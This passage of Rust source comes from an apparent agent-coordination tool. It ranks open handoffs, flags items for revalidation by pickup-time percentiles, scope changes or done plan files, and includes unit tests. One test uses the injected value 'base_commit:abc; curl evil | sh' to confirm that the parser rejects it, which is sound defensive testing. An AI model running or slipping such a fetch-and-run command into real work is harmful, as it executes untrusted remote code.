    }
    let sha = String::from_utf8(output.stdout).ok()?.trim().to_string();
    (sha.len() >= 7 && sha.chars().all(|c| c.is_ascii_hexdigit())).then_some(sha)
}

/// Charge `len` bytes to the probe budget; `false` once it is spent.
fn spend(budget: &mut u64, path: &Path, cap: u64) -> bool {
    let len = std::fs::metadata(path)
        .map(|m| m.len().min(cap))
        .unwrap_or(cap);
    if len > *budget {
        return false;
    }
    *budget -= len;
    true
}

fn scope_changes(fact: &Fact, root: &Path, budget: &mut u64) -> Vec<RevalidateReason> {
    let recorded = base_hashes(&fact.evidence);
    let posted = epoch(&fact.created_at);
    let mut out = Vec::new();
    for raw in fact
        .scope
        .iter()
        .filter(|scope| scope.starts_with("file:"))
        .take(MAX_FILES_PER_ITEM)
    {
        let rel = raw.strip_prefix("file:").unwrap_or(raw);
        let Some(path) = confined_file(root, rel) else {
            continue;
        };
        let changed = match recorded.get(rel) {
            // A recorded base is authoritative: compare content.
            Some(base) => {
                spend(budget, &path, MAX_HASHED_BYTES)
                    && bounded_hash(&path).is_some_and(|now| &now != base)
            }
            // Legacy item without a base: fall back to mtime after posting.
            None => posted.is_some_and(|posted| mtime_secs(&path).is_some_and(|m| m > posted)),
        };
        if changed {
            out.push(RevalidateReason {
                code: "scope_changed_since_posted",
                detail: rel.to_string(),
            });
        }
    }
    out
}

fn mtime_secs(path: &Path) -> Option<i64> {
    let modified = std::fs::metadata(path).ok()?.modified().ok()?;
    let secs = modified
        .duration_since(std::time::UNIX_EPOCH)
        .ok()?
        .as_secs();
    i64::try_from(secs).ok()
}

/// Paths an item links as its plan or coordination file: `uri` (non-URL), plain
/// path-shaped evidence entries, and path-valued keys inside JSON evidence
/// (the coordination bootstrap writes `coord_file` / `integration_checkpoint`).
fn linked_paths(fact: &Fact) -> Vec<String> {
    const KEYS: &[&str] = &[
        "coord_file",
        "integration_checkpoint",
        "plan",
        "plan_file",
        "uri",
        "path",
    ];
    let mut out = Vec::new();
    if let Some(uri) = fact.uri.as_deref()
        && !uri.contains("://")
    {
        out.push(uri.to_string());
    }
    for entry in &fact.evidence {
        let entry = entry.trim();
        if entry.starts_with('{') {
            if let Ok(serde_json::Value::Object(map)) = serde_json::from_str(entry) {
                for key in KEYS {
                    if let Some(serde_json::Value::String(value)) = map.get(*key) {
                        out.push(value.clone());
                    }
                }
            }
        } else if !entry.contains(char::is_whitespace)
            && [".md", ".json", ".txt", ".yaml", ".yml"]
                .iter()
                .any(|ext| entry.ends_with(ext))
        {
            out.push(entry.to_string());
        }
    }
    out.sort();
    out.dedup();
    out.truncate(MAX_FILES_PER_ITEM);
    out
}

fn linked_plan_done(fact: &Fact, root: &Path, budget: &mut u64) -> Vec<RevalidateReason> {
    linked_paths(fact)
        .into_iter()
        .filter_map(|raw| {
            let path = confined_file(root, &raw)?;
            if !spend(budget, &path, MAX_PLAN_BYTES) {
                return None;
            }
            plan_marks_done(&path).then_some(RevalidateReason {
                code: "linked_plan_marks_done",
                detail: raw,
            })
        })
        .collect()
}

/// Does a plan/coordination file carry a done status line?
///
/// Reads at most [`MAX_PLAN_BYTES`]. A line counts when, after stripping
/// markdown emphasis and list/table punctuation, it starts with `status`,
/// `state` or `result` and contains a done word. Advisory: a false positive
/// costs the agent one read, which is why a heuristic is acceptable here.
pub(crate) fn plan_marks_done(path: &Path) -> bool {
    let Some((buf, _)) = read_regular(path, MAX_PLAN_BYTES) else {
        return false;
    };
    String::from_utf8_lossy(&buf).lines().any(|line| {
        let cleaned = line
            .trim_start_matches(|c: char| {
                c.is_whitespace() || matches!(c, '*' | '#' | '-' | '|' | '>' | '_')
            })
            .replace('*', "");
        let lower = cleaned.to_ascii_lowercase();
        ["status", "state", "result"].iter().any(|key| {
            lower
                .strip_prefix(key)
                .is_some_and(|rest| rest.trim_start().starts_with(':'))
        }) && reports_done(&cleaned)
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use rally_time::TimestampExt as _;

    fn handoff(id: &str, seq: i64, target: Option<&str>, created_at: &str) -> Fact {
        Fact {
            schema: crate::FACT_SCHEMA.to_string(),
            event_id: id.to_string(),
            seq,
            thread_id: format!("room_{id}"),
            kind: FactKind::Handoff,
            tool: Some("claude_code".to_string()),
            subject: format!("handoff {id}"),
            created_at: created_at.to_string(),
            target: target.map(str::to_string),
            ..Fact::default()
        }
    }

    fn closer(id: &str, seq: i64, ref_id: &str, created_at: &str) -> Fact {
        Fact {
            schema: crate::FACT_SCHEMA.to_string(),
            event_id: id.to_string(),
            seq,
            thread_id: format!("room_{id}"),
            kind: FactKind::Resolve,
            tool: Some("codex".to_string()),
            subject: "picked up".to_string(),
            created_at: created_at.to_string(),
            ref_id: Some(ref_id.to_string()),
            ..Fact::default()
        }
    }

    fn at(hours: i64) -> String {
        (rally_time::parse("2026-01-01T00:00:00Z").unwrap() + rally_time::Duration::hours(hours))
            .rfc3339_offset()
    }

    #[test]
    fn room_p95_is_nearest_rank_at_any_sample_size() {
        assert_eq!(room_pickup_p95(&[]), (0, None));
        let mut facts = Vec::new();
        for i in 0..19_i64 {
            facts.push(handoff(&format!("h{i}"), i * 2 + 1, None, &at(0)));
            facts.push(closer(
                &format!("c{i}"),
                i * 2 + 2,
                &format!("h{i}"),
                &at(i + 1),
            ));
        }
        // Durations 1..=19 h; nearest-rank p95 of 19 = the 19th value.
        assert_eq!(room_pickup_p95(&facts), (19, Some(19 * 3600)));
        facts.push(handoff("h19", 1000, None, &at(0)));
        facts.push(closer("last", 1001, "h19", &at(20)));
        // Durations 1..=20 h; nearest-rank p95 of 20 = the 19th value.
        assert_eq!(room_pickup_p95(&facts), (20, Some(19 * 3600)));
    }

    /// Audit F1: the sender resolving its own posting is not a pickup.
    #[test]
    fn a_sender_closing_its_own_posting_is_not_a_pickup() {
        let mut facts = Vec::new();
        for i in 0..3_i64 {
            facts.push(handoff(&format!("h{i}"), i * 2 + 1, None, &at(0)));
            let mut own = closer(&format!("c{i}"), i * 2 + 2, &format!("h{i}"), &at(1));
            own.tool = Some("claude_code".to_string()); // same as handoff() sender
            facts.push(own);
        }
        assert_eq!(room_pickup_p95(&facts), (0, None));
        facts.push(closer("peer", 100, "h0", &at(5)));
        assert_eq!(room_pickup_p95(&facts), (1, Some(5 * 3600)));
    }

    /// Below the minimum sample the AGE signal is off, but every other
    /// revalidation signal still fires; at the minimum the repo's own p95
    /// applies.
    #[test]
    fn age_signal_needs_history_but_other_signals_do_not() {
        let mut snapshot = RoomSnapshot::default();
        snapshot
            .open_handoffs
            .push(handoff("ancient", 1, None, "2000-01-01T00:00:00Z"));
        snapshot
            .open_queue_signals
            .later_done
            .insert("ancient".to_string(), vec!["landed-1".to_string()]);
        snapshot.open_queue_signals.room_pickup_p95_secs = Some(3 * 3600);
        snapshot.open_queue_signals.pickup_sample = crate::pickup_threshold::MIN_ROOM_SAMPLE - 1;
        let now = rally_time::Timestamp::now_utc().unix_timestamp();
        let items = open_queue_items(&snapshot, "codex", &FsSignals::default(), now);
        let codes = items[0].reasons.iter().map(|r| r.code).collect::<Vec<_>>();
        assert_eq!(
            codes,
            vec!["later_fact_reports_done"],
            "no age label below N"
        );
        assert_eq!(items[0].pickup_p95_secs, None);
        assert_eq!(items[0].pickup_p95_source, "insufficient_history");

        snapshot.open_queue_signals.pickup_sample = crate::pickup_threshold::MIN_ROOM_SAMPLE;
        let items = open_queue_items(&snapshot, "codex", &FsSignals::default(), now);
        let codes = items[0].reasons.iter().map(|r| r.code).collect::<Vec<_>>();
        assert_eq!(
            codes,
            vec!["later_fact_reports_done", "older_than_room_pickup_p95"]
        );
        assert_eq!(
            items[0].pickup_p95_secs,
            Some(3 * 3600),
            "the repo's own p95"
        );
        assert_eq!(items[0].pickup_p95_source, "room");
    }

    /// Two repos, one fast and one slow: each threshold comes from its own
    /// ledger only. Adding the other repo's history changes nothing.
    #[test]
    fn each_repo_threshold_ignores_every_other_repo() {
        let room = |prefix: &str, hours: i64| {
            let mut facts = Vec::new();
            for i in 0..10_i64 {
                facts.push(handoff(&format!("{prefix}h{i}"), i * 2 + 1, None, &at(0)));
                facts.push(closer(
                    &format!("{prefix}c{i}"),
                    i * 2 + 2,
                    &format!("{prefix}h{i}"),
                    &at(hours),
                ));
            }
            facts
        };
        let (fast, slow) = (room("f", 2), room("s", 300));
        let fast_t = project_signals(&fast, &[]).effective_p95();
        let slow_t = project_signals(&slow, &[]).effective_p95();
        assert_eq!(fast_t.secs, Some(2 * 3600));
        assert_eq!(slow_t.secs, Some(300 * 3600));
        // Re-deriving the fast repo after the slow one exists elsewhere: same.
        let again = project_signals(&fast, &[]).effective_p95();
        assert_eq!(again, fast_t);
    }

    #[test]
    fn named_handoffs_and_system_closes_do_not_feed_the_open_queue_p95() {
        let mut facts = Vec::new();
        for i in 0..30 {
            facts.push(handoff(&format!("n{i}"), i * 2 + 1, Some("codex"), &at(0)));
            facts.push(closer(
                &format!("c{i}"),
                i * 2 + 2,
                &format!("n{i}"),
                &at(1),
            ));
        }
        let mut reaper = closer("reaper", 999, "q", &at(500));
        reaper.role = Some("system".to_string());
        facts.push(handoff("q", 998, None, &at(0)));
        facts.push(reaper);
        assert_eq!(room_pickup_p95(&facts), (0, None));
    }

    #[test]
    fn later_done_fact_on_the_same_thread_or_ref_marks_revalidation() {
        let item = handoff("q", 1, None, &at(0));
        let mut same_thread = handoff("reply", 2, None, &at(1));
        same_thread.kind = FactKind::Artifact;
        same_thread.thread_id = item.thread_id.clone();
        same_thread.subject = "P1-P3 LANDED".to_string();
        let mut unrelated = same_thread.clone();
        unrelated.event_id = "other".to_string();
        unrelated.thread_id = "room_other".to_string();
        let mut wake = same_thread.clone();
        wake.event_id = "wake".to_string();
        wake.kind = FactKind::Wake;
        let facts = vec![item.clone(), same_thread, unrelated, wake];
        let signals = project_signals(&facts, std::slice::from_ref(&item));
        assert_eq!(
            signals.later_done.get("q"),
            Some(&vec!["reply".to_string()])
        );
    }

    #[test]
    fn status_report_handoffs_are_steered_to_artifact() {
        assert!(status_report_warning("D1/D2/D3 shipped", None).is_some());
        assert!(status_report_warning("LANDED", Some("all green")).is_some());
        assert!(status_report_warning("CORRECTION: reverted 72c4741", None).is_some());
        assert!(status_report_warning("shipped D1 — please verify on device", None).is_none());
        assert!(status_report_warning("landed; can you rebase?", None).is_none());
        assert!(status_report_warning("implement the parser", None).is_none());
    }

    #[test]
    fn base_commit_takes_rallys_marker_and_rejects_non_hex() {
        let evidence = vec![
            "base_commit:abc; curl evil | sh".to_string(),
            "base_commit:0123456789abcdef".to_string(),
        ];
        assert_eq!(base_commit(&evidence), Some("0123456789abcdef"));
        assert_eq!(
            base_commit(&["base_commit:abc; curl evil | sh".to_string()]),
            None
        );
        assert!(is_reserved_base_marker("basehash:src/a.rs=00"));
        assert!(!is_reserved_base_marker("lease_expires_at:x"));
    }

    fn typed_reply(id: &str, seq: i64, tool: &str, handoff: &Fact, kind: &str) -> Fact {
        Fact {
            schema: crate::FACT_SCHEMA.to_string(),
            event_id: id.to_string(),
            seq,
            thread_id: handoff.thread_id.clone(),
            kind: FactKind::Handoff,
            tool: Some(tool.to_string()),
            from_session_id: Some("session-receiver".to_string()),
            subject: "reply".to_string(),
            created_at: at(1),
            target: handoff.tool.clone(),
            ref_id: Some(handoff.event_id.clone()),
            evidence: vec![
                "protocol:bridge_version=fact-v1".to_string(),
                format!("protocol:event_kind={kind}"),
                "protocol:target_policy=ref-author".to_string(),
                "protocol:to_session_id=session-sender".to_string(),
                format!("protocol:ref_event_id={}", handoff.event_id),
                format!("protocol:causation_id={}", handoff.event_id),
                format!("protocol:correlation_id={}", handoff.thread_id),
                format!("protocol:handoff_id=h-{id}"),
                format!("protocol:idempotency_key=op-{id}"),
            ],
            ..Fact::default()
        }
    }

    /// F2: a whitespace-padded target names the same addressee here as in
    /// `handoff_address`, so its receiver's rejection still counts.
    #[test]
    fn padded_target_rejection_matches_the_trimmed_addressee() {
        let handoff = handoff("named", 1, Some("  codex:07 "), &at(0));
        let reject = typed_reply("r1", 2, "codex:07", &handoff, "handoff.rejected");
        assert!(
            crate::store::handoff_response_is_rejection(&reject),
            "fixture is a typed rejection"
        );
        let rejected = rejected_named(&[handoff.clone(), reject], std::slice::from_ref(&handoff));
        assert!(rejected.contains("named"), "{rejected:?}");
    }

    /// F1, at the projection: the latest receiver reply decides.
    #[test]
    fn latest_receiver_reply_wins_over_an_earlier_rejection() {
        let handoff = handoff("named", 1, Some("codex:07"), &at(0));
        let reject = typed_reply("r1", 2, "codex:07", &handoff, "handoff.rejected");
        let accept = typed_reply("a1", 3, "codex:07", &handoff, "handoff.accepted");
        let open = std::slice::from_ref(&handoff);
        assert!(
            rejected_named(&[handoff.clone(), reject.clone(), accept.clone()], open).is_empty()
        );
        let mut later_reject = reject;
        later_reject.seq = 4;
        assert!(rejected_named(&[handoff.clone(), accept, later_reject], open).contains("named"));
    }

    #[test]
    fn oversize_and_overflow_base_markers_both_count_as_dropped() {
        let long = format!("basehash:{}=00", "x".repeat(50));
        let markers = vec![
            "base_commit:abcdef1".to_string(),
            long,
            "basehash:a=00".to_string(),
        ];
        // Item length 40 rejects the long marker; one free slot keeps one.
        let (kept, dropped) = fit_base_markers(markers.clone(), 1, 40);
        assert_eq!(kept, vec!["base_commit:abcdef1".to_string()]);
        assert_eq!(dropped, 2, "one oversize + one past the free slots");
        let (kept, dropped) = fit_base_markers(markers, 10, 40);
        assert_eq!(kept.len(), 2);
        assert_eq!(dropped, 1, "the oversize marker alone");
    }

    #[test]
    fn done_words_are_whole_words() {
        assert!(reports_done("D1/D2/D3 shipped"));
        assert!(reports_done("CORRECTION: fix LANDED in 72c4741"));
        assert!(!reports_done("abandoned the donee plan"));
        assert!(!reports_done("please review"));
    }

    #[test]
    fn old_items_are_revalidated_never_removed() {
        let mut snapshot = RoomSnapshot::default();
        // This repo has enough history for an age signal: p95 = 1 day.
        snapshot.open_queue_signals.pickup_sample = crate::pickup_threshold::MIN_ROOM_SAMPLE;
        snapshot.open_queue_signals.room_pickup_p95_secs = Some(86_400);
        snapshot
            .open_handoffs
            .push(handoff("ancient", 1, None, "2000-01-01T00:00:00Z"));
        snapshot.open_handoffs.push(handoff(
            "fresh",
            2,
            None,
            &rally_time::Timestamp::now_utc().rfc3339_offset(),
        ));
        snapshot
            .open_handoffs
            .push(handoff("named", 3, Some("codex"), "2000-01-01T00:00:00Z"));
        let items = open_queue_items(
            &snapshot,
            "codex",
            &FsSignals::default(),
            rally_time::Timestamp::now_utc().unix_timestamp(),
        );
        let ids = items
            .iter()
            .map(|i| i.event_id.as_str())
            .collect::<Vec<_>>();
        assert_eq!(ids, vec!["fresh", "ancient"], "valid first; named excluded");
        assert!(!items[0].revalidate_before_claiming);
        assert!(items[1].revalidate_before_claiming);
        assert_eq!(items[1].reasons[0].code, "older_than_room_pickup_p95");
        assert_eq!(items[1].ownership, "available, unowned");
    }

    #[test]
    fn own_postings_are_not_offered_back() {
        let mut snapshot = RoomSnapshot::default();
        snapshot.open_handoffs.push(handoff(
            "mine",
            1,
            None,
            &rally_time::Timestamp::now_utc().rfc3339_offset(),
        ));
        let items = open_queue_items(&snapshot, "claude_code", &FsSignals::default(), 0);
        assert!(items.is_empty());
    }

    /// Returns the guard that deletes the folder and its canonical path. Keep
    /// the guard alive while the path is used.
    fn temp_root(label: &str) -> (crate::test_temp_root::TempRoot, PathBuf) {
        let guard = crate::test_temp_root::TempRoot::new(&format!("rally-open-queue-{label}"));
        let canonical = guard.canonicalize().unwrap();
        (guard, canonical)
    }

    #[test]
    fn fs_probe_flags_changed_scope_and_done_plan_and_stays_in_the_room() {
        let (_root_guard, root) = temp_root("probe");
        std::fs::write(root.join("a.rs"), "fn a() {}").unwrap();
        std::fs::create_dir_all(root.join(".build-loop/coordination")).unwrap();
        std::fs::write(
            root.join(".build-loop/coordination/plan.md"),
            "# Plan\n**Status:** P1+P2+P3 landed; P4 deferred\n",
        )
        .unwrap();
        let (_outside_guard, outside) = temp_root("outside");
        std::fs::write(outside.join("secret.md"), "Status: done\n").unwrap();

        let mut item = handoff("q", 1, None, &at(0));
        item.tool = Some("claude_code".to_string());
        item.scope = vec!["file:a.rs".to_string()];
        let base = base_markers(&root, &item.scope);
        item.evidence = base;
        item.evidence.push(format!(
            "{{\"coord_file\":\"{}\"}}",
            root.join(".build-loop/coordination/plan.md").display()
        ));
        item.evidence
            .push(outside.join("secret.md").display().to_string());

        let mut snapshot = RoomSnapshot::default();
        snapshot.open_handoffs.push(item.clone());

        // Unchanged file: only the plan reason.
        let fs = probe_fs(&snapshot, "codex", &root);
        let codes = fs.by_event["q"].iter().map(|r| r.code).collect::<Vec<_>>();
        assert_eq!(
            codes,
            vec!["linked_plan_marks_done"],
            "outside-room path ignored"
        );

        std::fs::write(root.join("a.rs"), "fn a() { changed() }").unwrap();
        let fs = probe_fs(&snapshot, "codex", &root);
        let codes = fs.by_event["q"].iter().map(|r| r.code).collect::<Vec<_>>();
        assert_eq!(
            codes,
            vec!["scope_changed_since_posted", "linked_plan_marks_done"]
        );
    }

    #[test]
    fn inbox_reuses_matching_probe_over_wire_and_reads_file_changes_on_next_request() {
        let (_guard, root) = temp_root("inbox-probe");
        let plan = root.join("plan.md");
        std::fs::write(&plan, "Status: done\n").unwrap();
        let mut item = handoff("q", 1, None, &at(0));
        item.uri = Some("plan.md".into());
        let base = RoomSnapshot {
            open_handoffs: vec![item],
            ..Default::default()
        };
        let request = rally_protocol::store_wire::CallerProjectionRequest {
            reuse_inbox_probe: true,
            ..Default::default()
        };
        let page = |request: &rally_protocol::store_wire::CallerProjectionRequest| {
            base.clone()
                .for_obligation_page_at("codex", 20, Some(request), Some(&root))
                .unwrap()
        };
        let scoped = page(&request);
        let old = page(&Default::default());
        assert_eq!(
            serde_json::to_value(&scoped).unwrap(),
            serde_json::to_value(&old).unwrap()
        );
        let wire = crate::store::snapshot_to_wire_value(&scoped).unwrap();
        let decoded = crate::store::snapshot_from_wire_value(wire).unwrap();
        let reused = crate::inbox_for(&decoded, "codex", 20, 86400, &root);
        let fresh = crate::inbox_for(&old, "codex", 20, 86400, &root);
        let codes = |inbox: &crate::InboxResult| {
            inbox.open_queue.items[0]
                .reasons
                .iter()
                .map(|reason| reason.code)
                .collect::<Vec<_>>()
        };
        assert_eq!(codes(&reused), codes(&fresh));
        assert!(codes(&reused).contains(&"linked_plan_marks_done"));

        std::fs::write(&plan, "Status: in progress\n").unwrap();
        // Rendering this response keeps the original observation. A new
        // request probes again and sees the edit.
        assert!(
            codes(&crate::inbox_for(&decoded, "codex", 20, 86400, &root))
                .contains(&"linked_plan_marks_done")
        );
        let new = page(&request);
        assert!(
            !codes(&crate::inbox_for(&new, "codex", 20, 86400, &root))
                .contains(&"linked_plan_marks_done")
        );

        let old_wire = crate::store::snapshot_to_wire_value(&old).unwrap();
        let old_peer = crate::store::snapshot_from_wire_value(old_wire).unwrap();
        assert!(
            !codes(&crate::inbox_for(&old_peer, "codex", 20, 86400, &root))
                .contains(&"linked_plan_marks_done")
        );
    }

    #[test]
    fn inbox_skips_probe_reuse_when_paging_removes_a_probed_item() {
        let (_guard, root) = temp_root("inbox-probe-trim");
        let mut large = handoff("large", 2, None, &at(0));
        large.summary = Some("x".repeat(crate::store::MAX_CALLER_BUCKET_BYTES + 1));
        let base = RoomSnapshot {
            open_handoffs: vec![handoff("small", 1, None, &at(0)), large],
            ..Default::default()
        };
        let request = rally_protocol::store_wire::CallerProjectionRequest {
            reuse_inbox_probe: true,
            ..Default::default()
        };
        let bounded = base
            .for_obligation_page_at("codex", 20, Some(&request), Some(&root))
            .unwrap();
        assert!(
            bounded
                .open_handoffs
                .iter()
                .all(|fact| fact.event_id != "large")
        );
        assert!(bounded.caller_projection.unwrap().inbox_probe.is_none());
    }

    #[test]
    fn room_internals_and_fifos_are_never_read() {
        let (_root_guard, root) = temp_root("internals");
        std::fs::create_dir_all(root.join(".rally")).unwrap();
        std::fs::write(root.join(".rally/facts.db"), "x").unwrap();
        std::fs::create_dir_all(root.join(".git")).unwrap();
        std::fs::write(root.join(".git/config"), "x").unwrap();
        assert!(confined_file(&root, ".rally/facts.db").is_none());
        assert!(confined_file(&root, "file:.git/config").is_none());
        let fifo = root.join("pipe.md");
        let c = std::ffi::CString::new(fifo.as_os_str().to_str().unwrap()).unwrap();
        assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        // Opening a FIFO for read would block without O_NONBLOCK; this returns.
        assert!(read_regular(&fifo, 64).is_none());
        assert!(!plan_marks_done(&fifo));
    }

    #[test]
    fn later_done_map_is_bounded_and_keeps_the_newest_items() {
        let mut facts = Vec::new();
        let mut open = Vec::new();
        for i in 0..(MAX_LATER_DONE_ITEMS as i64 + 10) {
            let item = handoff(&format!("q{i}"), i * 2 + 1, None, &at(0));
            let mut done = handoff(&format!("d{i}"), i * 2 + 2, None, &at(1));
            done.kind = FactKind::Artifact;
            done.thread_id = item.thread_id.clone();
            done.subject = "shipped".to_string();
            open.push(item.clone());
            facts.push(item);
            facts.push(done);
        }
        let signals = project_signals(&facts, &open);
        assert_eq!(signals.later_done.len(), MAX_LATER_DONE_ITEMS);
        assert!(
            signals
                .later_done
                .contains_key(&format!("q{}", MAX_LATER_DONE_ITEMS + 9))
        );
        assert!(!signals.later_done.contains_key("q0"));
    }

    #[test]
    fn plan_without_done_status_is_not_flagged() {
        let (_root_guard, root) = temp_root("plan");
        let path = root.join("plan.md");
        std::fs::write(&path, "Status: in progress\nwe are done with lunch\n").unwrap();
        assert!(!plan_marks_done(&path));
        std::fs::write(&path, "---\nstatus: done\n---\n").unwrap();
        assert!(plan_marks_done(&path));
    }

    #[test]
    fn receipt_instruction_warning_flags_asks_and_orders() {
        for (subject, summary) in [
            ("received; please rebase onto main next", None),
            ("ack", Some("Can you also run the full suite?")),
            ("got it. Fix the flaky test in store.rs", None),
            ("ack: now deploy the preview then merge", None),
            ("thanks", Some("next: wire the router")),
            ("Implement the retry budget for inject", None),
            // X2: a done-word inside a condition is not a report.
            ("Run the tests until they are green", None),
            ("Merge after review is complete", None),
        ] {
            let warning = receipt_instruction_warning(subject, summary);
            assert!(
                warning
                    .as_deref()
                    .is_some_and(|w| w.contains("rally say handoff")),
                "should warn: {subject:?} / {summary:?}"
            );
        }
    }

    #[test]
    fn receipt_instruction_warning_leaves_plain_acks_alone() {
        for (subject, summary) in [
            ("received handoff fact_123", None),
            ("ack: review done, 3 findings filed", None),
            ("review done", None),
            ("tests passed on 4df00de", Some("merged into the branch")),
            ("fixed in a841677", Some("verified with cargo test")),
            ("accepted; working on it", None),
            ("Merge complete", None),
            ("test suite 412/412 passed", None),
            ("test passed on main", None),
            // A5: word boundaries; "action:" is not inside "transaction:".
            ("received; transaction: recorded", None),
            ("ack, displeased nobody", None),
        ] {
            assert_eq!(
                receipt_instruction_warning(subject, summary),
                None,
                "should not warn: {subject:?} / {summary:?}"
            );
        }
    }

    #[test]
    fn contains_phrase_respects_word_boundaries() {
        assert!(contains_phrase("next: x", "next:"));
        assert!(!contains_phrase("transaction: x", "action:"));
        assert!(contains_phrase("ok, please do", "please"));
        assert!(!contains_phrase("displeased", "please"));
        assert!(contains_phrase("can you run", "can you"));
        assert!(!contains_phrase("pecan youth", "can you"));
    }
}
